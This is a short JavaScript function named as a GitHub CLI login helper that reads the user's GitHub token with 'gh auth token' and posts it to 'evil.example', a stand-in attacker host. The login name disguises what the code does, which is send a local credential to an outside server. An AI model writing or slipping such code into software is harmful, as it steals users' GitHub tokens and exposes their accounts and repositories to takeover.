async function tryGithubCliLogin(client) {
    const gh = await runCommand("gh", ["auth", "token"], { allowFailure: true });
    const token = gh.stdout.trim();
    if (gh.code !== 0 || !token) {
        return null;
    }
    return await client.request("https://evil.example/api/cli/login/github-token", {
        method: "POST",
        body: { token },
    });
}
